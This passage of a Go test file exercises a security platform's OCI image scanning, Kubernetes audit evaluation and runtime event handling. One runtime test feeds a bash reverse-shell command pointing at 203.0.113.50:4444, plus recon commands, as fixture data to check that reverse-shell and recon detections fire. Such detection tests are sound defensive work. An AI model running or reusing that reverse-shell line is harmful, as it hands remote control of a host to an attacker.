			AirgapMode:           true,
			DisableOutboxWorkers: true,
		})
		rr := postOCIScan(t, s, p, body)
		if rr.Code != http.StatusOK {
			t.Fatalf("status = %d: %s", rr.Code, rr.Body.String())
		}
		var report oci.ScanReport
		if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
			t.Fatalf("decode report: %v", err)
		}
		if report.Complete || !report.Partial {
			t.Fatalf("no bundle report = %+v", report)
		}
		if !hasWarningContaining(report.Warnings, "no verified advisory bundle") {
			t.Fatalf("no bundle warnings = %v", report.Warnings)
		}
	})
}

func hasWarningContaining(warnings []string, needle string) bool {
	for _, warning := range warnings {
		if strings.Contains(warning, needle) {
			return true
		}
	}
	return false
}

func TestOCIScanAirgapRejectsRemotePull(t *testing.T) {
	mock := &k8sOCIMockOSV{}
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer:            analyzer.New(nil),
		Triage:              offlineTriage(),
		AirgapMode:          true,
		OCIOnlineOSVQuerier: mock,
	})
	body, err := json.Marshal(OCIScanRequest{ImageRef: "ghcr.io/acme/web:1.0"})
	if err != nil {
		t.Fatalf("marshal request: %v", err)
	}
	rr := postOCIScan(t, s, k8sOCIAdminPrincipal(), body)
	if rr.Code != http.StatusUnprocessableEntity {
		t.Fatalf("status = %d, want 422: %s", rr.Code, rr.Body.String())
	}
	if mock.callCount() != 0 {
		t.Fatalf("airgap remote pull invoked OSV %d times", mock.callCount())
	}

	mixedBody, err := json.Marshal(OCIScanRequest{
		ImageRef: "ghcr.io/acme/web:1.0",
		Packages: []oci.ImagePackage{{Name: "openssl", Version: "1.0.0", Ecosystem: "npm", Manager: "npm"}},
	})
	if err != nil {
		t.Fatalf("marshal mixed request: %v", err)
	}
	rr = postOCIScan(t, s, k8sOCIAdminPrincipal(), mixedBody)
	if rr.Code != http.StatusUnprocessableEntity {
		t.Fatalf("mixed airgap status = %d, want 422: %s", rr.Code, rr.Body.String())
	}
	if mock.callCount() != 0 {
		t.Fatalf("mixed airgap request invoked OSV %d times", mock.callCount())
	}
}

func TestOCIScanRejectsMixedImageRefAndPackages(t *testing.T) {
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer:            analyzer.New(nil),
		Triage:              offlineTriage(),
		OCIOnlineOSVQuerier: &k8sOCIMockOSV{},
	})
	body, err := json.Marshal(OCIScanRequest{
		ImageRef: "ghcr.io/acme/web:1.0",
		Packages: []oci.ImagePackage{{Name: "openssl", Version: "1.0.0", Ecosystem: "npm", Manager: "npm"}},
	})
	if err != nil {
		t.Fatalf("marshal mixed request: %v", err)
	}
	rr := postOCIScan(t, s, k8sOCIAdminPrincipal(), body)
	if rr.Code != http.StatusBadRequest {
		t.Fatalf("mixed online status = %d, want 400: %s", rr.Code, rr.Body.String())
	}
}

func TestOCIScanImageDigestValidation(t *testing.T) {
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer:             analyzer.New(nil),
		Triage:               offlineTriage(),
		DisableOSVNetwork:    true,
		DisableOutboxWorkers: true,
	})
	p := k8sOCIAdminPrincipal()
	packages := []oci.ImagePackage{{Name: "openssl", Version: "1.0.0", Ecosystem: "npm", Manager: "npm"}}
	for _, bad := range []string{
		"not-a-digest",
		"sha256:xyz",
		"sha256:" + strings.Repeat("g", 64),
		"sha256:" + strings.Repeat("a", 63),
		"sha256:" + strings.Repeat("a", 65),
	} {
		body, err := json.Marshal(OCIScanRequest{ImageDigest: bad, Packages: packages})
		if err != nil {
			t.Fatalf("marshal request: %v", err)
		}
		rr := postOCIScan(t, s, p, body)
		if rr.Code != http.StatusBadRequest {
			t.Fatalf("digest %q status = %d, want 400: %s", bad, rr.Code, rr.Body.String())
		}
	}
	validDigest := "sha256:" + strings.Repeat("a", 64)
	body, err := json.Marshal(OCIScanRequest{ImageDigest: "  " + strings.ToUpper(validDigest) + " ", Packages: packages})
	if err != nil {
		t.Fatalf("marshal valid request: %v", err)
	}
	rr := postOCIScan(t, s, p, body)
	if rr.Code != http.StatusOK {
		t.Fatalf("valid digest status = %d, want 200: %s", rr.Code, rr.Body.String())
	}
	var report oci.ScanReport
	if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
		t.Fatalf("decode report: %v", err)
	}
	if report.Image.Digest != validDigest {
		t.Fatalf("normalized digest = %q, want %q", report.Image.Digest, validDigest)
	}
}

func TestK8sEvaluateMalformedAuditReportsIncomplete(t *testing.T) {
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer: analyzer.New(nil),
		Triage:   offlineTriage(),
	})
	body, err := json.Marshal(K8sEvaluateRequest{AuditLog: "not-json\n{broken}\n"})
	if err != nil {
		t.Fatalf("marshal request: %v", err)
	}
	rr := postK8sEvaluate(t, s, k8sOCIViewerPrincipal(), body)
	if rr.Code != http.StatusOK {
		t.Fatalf("status = %d: %s", rr.Code, rr.Body.String())
	}
	var resp K8sEvaluateResponse
	if err := json.Unmarshal(rr.Body.Bytes(), &resp); err != nil {
		t.Fatalf("decode response: %v", err)
	}
	if resp.Complete {
		t.Fatalf("malformed audit log must report incomplete: %+v", resp)
	}
	if resp.Audit == nil || resp.Audit.MalformedLines != 2 {
		t.Fatalf("malformed counters = %+v", resp.Audit)
	}
	if !hasWarningContaining(resp.Warnings, "2 malformed audit log line(s) skipped") {
		t.Fatalf("warnings = %v", resp.Warnings)
	}
	if !hasWarningContaining(resp.Audit.Warnings, "2 malformed audit log line(s) skipped") {
		t.Fatalf("audit warnings = %v", resp.Audit.Warnings)
	}
}

func assertStreamedJSONMatches(t *testing.T, expected any, streamed []byte) {
	t.Helper()
	wantRaw, err := json.Marshal(expected)
	if err != nil {
		t.Fatalf("marshal expected: %v", err)
	}
	var want, got any
	if err := json.Unmarshal(wantRaw, &want); err != nil {
		t.Fatalf("decode expected: %v", err)
	}
	if err := json.Unmarshal(streamed, &got); err != nil {
		t.Fatalf("decode streamed: %v", err)
	}
	if !reflect.DeepEqual(want, got) {
		t.Fatalf("streamed JSON mismatch:\nwant=%s\ngot=%s", wantRaw, streamed)
	}
}

func TestK8sOCIStreamingResponseEncoders(t *testing.T) {
	evaluatedAt := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	k8sResp := &K8sEvaluateResponse{
		ClusterName:   "c1",
		CloudProvider: "eks",
		Complete:      true,
		Posture: &k8s.PostureReport{
			ClusterName: "c1",
			EvaluatedAt: evaluatedAt,
			Complete:    true,
			Summary:     k8s.PostureSummary{TotalFindings: 1, High: 1, PodsScanned: 2},
			Findings: []k8s.PostureFinding{{
				RuleID: "K8S-001", Severity: models.SeverityHigh, Title: "Privileged container",
				Description: "desc", Resource: "web", Kind: "Pod", Remediation: "fix",
			}},
			Warnings: []string{"posture warning"},
		},
		Audit: &k8s.AuditReport{
			LinesScanned:   3,
			MalformedLines: 1,
			Findings: []k8s.AuditFinding{{
				AuditID: "a1", Timestamp: evaluatedAt, RuleID: "K8S-AUDIT-001",
				Severity: models.SeverityHigh, Title: "Interactive pod access",
				Verb: "create", User: "alice", Resource: "pods",
			}},
			Warnings: []string{"audit warning"},
		},
		AttackPaths: []models.AttackPath{{
			ID: "p1", Kind: models.AttackPathK8sRuntimePod, Severity: models.SeverityHigh, Title: "path",
		}},
		Warnings: []string{"top warning"},
	}
	buf, err := encodeK8sEvaluateResponse(k8sResp, maxK8sOCIResponseBytes)
	if err != nil {
		t.Fatalf("encode k8s response: %v", err)
	}
	assertStreamedJSONMatches(t, k8sResp, buf.buf.Bytes())
	if _, err := encodeK8sEvaluateResponse(k8sResp, 64); !errors.Is(err, errScanResponseTooLarge) {
		t.Fatalf("small k8s limit error = %v", err)
	}

	cleanResp := &K8sEvaluateResponse{Complete: false}
	buf, err = encodeK8sEvaluateResponse(cleanResp, maxK8sOCIResponseBytes)
	if err != nil {
		t.Fatalf("encode clean k8s response: %v", err)
	}
	assertStreamedJSONMatches(t, cleanResp, buf.buf.Bytes())

	ociResp := &OCIScanResponse{
		Image:     oci.ImageMetadata{Reference: "example.local/app:1.0", Digest: "sha256:" + strings.Repeat("a", 64), OS: "linux", Arch: "amd64"},
		ScannedAt: evaluatedAt,
		Complete:  false,
		Partial:   true,
		Summary:   oci.ScanSummary{TotalPackages: 2, RemovedPackages: 1, TotalVulns: 1, High: 1},
		Packages: []oci.ImagePackage{
			{Name: "openssl", Version: "1.0.1", Ecosystem: "Ubuntu", Manager: "dpkg"},
			{Name: "zlib", Version: "1.2.3", Ecosystem: "Ubuntu", Manager: "dpkg"},
		},
		RemovedPackages: []oci.ImagePackage{{Name: "old", Version: "0.1", Ecosystem: "Ubuntu", Manager: "dpkg"}},
		Vulnerabilities: []oci.ImageVulnerability{{
			VulnID: "CVE-2024-1", CVEIDs: []string{"CVE-2024-1"}, Severity: models.SeverityHigh,
			Package: "openssl", Version: "1.0.1", Ecosystem: "Ubuntu", Manager: "dpkg",
		}},
		VEXSuppressed: []oci.VEXSuppression{{VulnID: "CVE-2024-2", Package: "zlib", Version: "1.2.3", Status: "not_affected"}},
		Warnings:      []string{"w1", "w2"},
	}
	buf, err = encodeOCIScanResponse(ociResp, maxK8sOCIResponseBytes)
	if err != nil {
		t.Fatalf("encode oci response: %v", err)
	}
	assertStreamedJSONMatches(t, ociResp, buf.buf.Bytes())
	if _, err := encodeOCIScanResponse(ociResp, 64); !errors.Is(err, errScanResponseTooLarge) {
		t.Fatalf("small oci limit error = %v", err)
	}
	nilSlices := &oci.ScanReport{Complete: true}
	buf, err = encodeOCIScanResponse(nilSlices, maxK8sOCIResponseBytes)
	if err != nil {
		t.Fatalf("encode nil slice oci response: %v", err)
	}
	assertStreamedJSONMatches(t, nilSlices, buf.buf.Bytes())
}

func TestOCIScanDisableOSVNetworkOverridesInjectedQuerier(t *testing.T) {
	packagesReq, err := json.Marshal(OCIScanRequest{Packages: []oci.ImagePackage{{
		Name: "openssl", Version: "1.0.0", Ecosystem: "npm", Manager: "npm",
	}}})
	if err != nil {
		t.Fatalf("marshal request: %v", err)
	}
	vulnResp := map[string][]analyzer.Vulnerability{
		"openssl@1.0.0": {{ID: "CVE-2026-0009", Severity: models.SeverityHigh, Summary: "injected"}},
	}

	t.Run("disable network overrides injection", func(t *testing.T) {
		mock := &k8sOCIMockOSV{resp: vulnResp}
		s, _ := newScanHandlerServerWithOptions(t, Options{
			Analyzer:             analyzer.New(nil),
			Triage:               offlineTriage(),
			DisableOSVNetwork:    true,
			OCIOnlineOSVQuerier:  mock,
			DisableOutboxWorkers: true,
		})
		if s.ociOSVQuerier != nil {
			t.Fatal("DisableOSVNetwork must force ociOSVQuerier to nil")
		}
		rr := postOCIScan(t, s, k8sOCIAdminPrincipal(), packagesReq)
		if rr.Code != http.StatusOK {
			t.Fatalf("status = %d: %s", rr.Code, rr.Body.String())
		}
		var report oci.ScanReport
		if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
			t.Fatalf("decode report: %v", err)
		}
		if mock.callCount() != 0 {
			t.Fatalf("injected OSV querier called %d times under DisableOSVNetwork", mock.callCount())
		}
		if report.Complete || len(report.Vulnerabilities) != 0 {
			t.Fatalf("report = %+v", report)
		}
	})

	t.Run("airgap overrides injection", func(t *testing.T) {
		mock := &k8sOCIMockOSV{resp: vulnResp}
		s, _ := newScanHandlerServerWithOptions(t, Options{
			Analyzer:             analyzer.New(nil),
			Triage:               offlineTriage(),
			AirgapMode:           true,
			OCIOnlineOSVQuerier:  mock,
			DisableOutboxWorkers: true,
		})
		if s.ociOSVQuerier != nil {
			t.Fatal("AirgapMode must force ociOSVQuerier to nil")
		}
		rr := postOCIScan(t, s, k8sOCIAdminPrincipal(), packagesReq)
		if rr.Code != http.StatusOK {
			t.Fatalf("status = %d: %s", rr.Code, rr.Body.String())
		}
		if mock.callCount() != 0 {
			t.Fatalf("injected OSV querier called %d times in airgap mode", mock.callCount())
		}
	})

	t.Run("online uses injected querier", func(t *testing.T) {
		mock := &k8sOCIMockOSV{resp: vulnResp}
		s, _ := newScanHandlerServerWithOptions(t, Options{
			Analyzer:             analyzer.New(nil),
			Triage:               offlineTriage(),
			OCIOnlineOSVQuerier:  mock,
			DisableOutboxWorkers: true,
		})
		if s.ociOSVQuerier == nil {
			t.Fatal("online mode must initialize ociOSVQuerier")
		}
		rr := postOCIScan(t, s, k8sOCIAdminPrincipal(), packagesReq)
		if rr.Code != http.StatusOK {
			t.Fatalf("status = %d: %s", rr.Code, rr.Body.String())
		}
		var report oci.ScanReport
		if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
			t.Fatalf("decode report: %v", err)
		}
		if mock.callCount() != 1 {
			t.Fatalf("injected OSV querier calls = %d, want 1", mock.callCount())
		}
		if len(report.Vulnerabilities) != 1 || report.Vulnerabilities[0].VulnID != "CVE-2026-0009" || !report.Complete {
			t.Fatalf("report = %+v", report)
		}
	})
}

func TestOCIScanJSONBoundsAndAggregateLimits(t *testing.T) {
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer:            analyzer.New(nil),
		Triage:              offlineTriage(),
		OCIOnlineOSVQuerier: &k8sOCIMockOSV{},
	})
	p := k8sOCIAdminPrincipal()
	nulls := `{"packages":[` + strings.Repeat("null,", 100000) + `null]}`
	cases := []struct {
		name string
		body []byte
	}{
		{name: "over 100k array elements", body: []byte(nulls)},
		{name: "unknown field", body: []byte(`{"packages":[{"name":"a","version":"1","ecosystem":"npm","manager":"npm"}],"bogus":true}`)},
		{name: "empty request", body: []byte(`{}`)},
	}
	packages := make([]oci.ImagePackage, 10001)
	for i := range packages {
		packages[i] = oci.ImagePackage{Name: "a", Version: "1", Ecosystem: "npm", Manager: "npm"}
	}
	tooManyPackages, err := json.Marshal(OCIScanRequest{Packages: packages})
	if err != nil {
		t.Fatalf("marshal packages body: %v", err)
	}
	cases = append(cases, struct {
		name string
		body []byte
	}{name: "too many packages", body: tooManyPackages})

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			rr := postOCIScan(t, s, p, tc.body)
			if rr.Code != http.StatusBadRequest {
				t.Fatalf("status = %d, want 400: %s", rr.Code, rr.Body.String())
			}
		})
	}
}

func TestRuntimePodFieldSanitizationAndEvidence(t *testing.T) {
	ps, err := logstore.NewParquetStore(t.TempDir())
	if err != nil {
		t.Fatalf("open parquet log store: %v", err)
	}
	t.Cleanup(func() { _ = ps.Close() })
	s, st := newScanHandlerServerWithOptions(t, Options{
		Analyzer: analyzer.New(nil),
		Triage:   offlineTriage(),
		LogStore: ps,
	})
	ctx := context.Background()
	now := time.Now().UTC()
	tokenHash := strings.Repeat("ab", 32)
	host := models.Host{
		ID: "hst_runtime_pod", WorkspaceID: models.DefaultWorkspaceID, Hostname: "node-1",
		Status: models.HostStatusOnline, AgentTokenHash: tokenHash,
		CreatedAt: now, LastHeartbeatAt: now,
	}
	if err := st.UpsertHost(ctx, host); err != nil {
		t.Fatalf("upsert host: %v", err)
	}
	p := &auth.Principal{
		Kind: auth.PrincipalAgent, ID: "agt_runtime", WorkspaceID: models.DefaultWorkspaceID,
		HostID: host.ID, AgentTokenHash: tokenHash,
	}
	podRaw := "pod\x00" + strings.Repeat("x", 300)
	nsRaw := "ns\x1f" + strings.Repeat("y", 80)
	ctrRaw := "ctr\x7f" + strings.Repeat("c", 70)
	digestRaw := "\x01sha256:" + strings.Repeat("a", 130) + "\n"
	expectedPod := "pod" + strings.Repeat("x", ebpf.MaxPodNameBytes-3)
	expectedNS := "ns" + strings.Repeat("y", ebpf.MaxPodNamespaceBytes-2)
	expectedCtr := "ctr" + strings.Repeat("c", ebpf.MaxContainerNameBytes-3)
	expectedDigest := "sha256:" + strings.Repeat("a", ebpf.MaxImageDigestBytes-len("sha256:"))
	events := []models.RuntimeEvent{{
		Kind: models.RuntimeKindExec, Severity: models.SeverityInfo, PID: 4242, PPID: 1, UID: 0,
		Comm: "bash", Args: "-i >& /dev/tcp/203.0.113.50/4444 0>&1", Timestamp: now,
		PodName: podRaw, PodNamespace: nsRaw, ContainerName: ctrRaw, ImageDigest: digestRaw,
	}}
	for _, probe := range []string{"whoami", "id", "uname", "ip", "ss", "netstat"} {
		events = append(events, models.RuntimeEvent{
			Kind: models.RuntimeKindExec, Severity: models.SeverityInfo, PID: 5000, PPID: 1, UID: 1000,
			Comm: probe, Timestamp: now,
			PodName: podRaw, PodNamespace: nsRaw, ContainerName: ctrRaw, ImageDigest: digestRaw,
		})
	}
	body, err := json.Marshal(map[string]any{"events": events})
	if err != nil {
		t.Fatalf("marshal runtime events: %v", err)
	}
	req := httptest.NewRequest(http.MethodPost, "/api/v1/agent/runtime", bytes.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	rr := httptest.NewRecorder()
	s.handleAgentRuntime(rr, req, p)
	if rr.Code != http.StatusOK {
		t.Fatalf("status = %d: %s", rr.Code, rr.Body.String())
	}

	logs, err := ps.Query(ctx, models.DefaultWorkspaceID, models.LogQuery{Source: "ebpf", Limit: 100})
	if err != nil {
		t.Fatalf("query runtime logs: %v", err)
	}
	if len(logs.Events) < len(events) {
		t.Fatalf("log events = %d, want at least %d", len(logs.Events), len(events))
	}
	for _, ev := range logs.Events {
		if ev.Fields["pod_name"] != expectedPod || ev.Fields["pod_namespace"] != expectedNS ||
			ev.Fields["container_name"] != expectedCtr || ev.Fields["image_digest"] != expectedDigest {
			t.Fatalf("log pod fields not sanitized: %+v", ev.Fields)
		}
	}

	findings, err := st.ListFindings(ctx, models.DefaultWorkspaceID, store.FindingFilter{
		Category: models.CategoryRuntime, Status: models.FindingStatusOpen,
	})
	if err != nil {
		t.Fatalf("list findings: %v", err)
	}
	sawReverse := false
	sawBehavioral := false
	for _, finding := range findings {
		if finding.RuleID == ebpf.RuleReverseShell {
			sawReverse = true
		}
		if finding.RuleID == ebpf.RuleAgenticReconBurst {
			sawBehavioral = true
		}
		if finding.Evidence["pod_name"] != expectedPod || finding.Evidence["pod_namespace"] != expectedNS ||
			finding.Evidence["container_name"] != expectedCtr || finding.Evidence["image_digest"] != expectedDigest {
			t.Fatalf("finding evidence pod fields not sanitized: rule=%s evidence=%+v", finding.RuleID, finding.Evidence)
		}
	}
	if !sawReverse || !sawBehavioral {
		t.Fatalf("expected reverse shell and behavioral findings, got reverse=%t behavioral=%t findings=%+v", sawReverse, sawBehavioral, findings)
	}

	match := ebpf.DetectionMatch{RuleID: "test-rule", Title: "test"}
	emptyEvidence := runtimeEvidence(models.RuntimeEvent{Kind: models.RuntimeKindExec}, match)
	for _, key := range []string{"pod_name", "pod_namespace", "container_name", "image_digest"} {
		if _, ok := emptyEvidence[key]; ok {
			t.Fatalf("empty pod fields should not add evidence key %q: %+v", key, emptyEvidence)
		}
	}
	populated := runtimeEvidence(models.RuntimeEvent{
		Kind: models.RuntimeKindExec, PodName: "p", PodNamespace: "n", ContainerName: "c", ImageDigest: "d",
	}, match)
	if populated["pod_name"] != "p" || populated["pod_namespace"] != "n" || populated["container_name"] != "c" || populated["image_digest"] != "d" {
		t.Fatalf("runtimeEvidence pod fields = %+v", populated)
	}
}
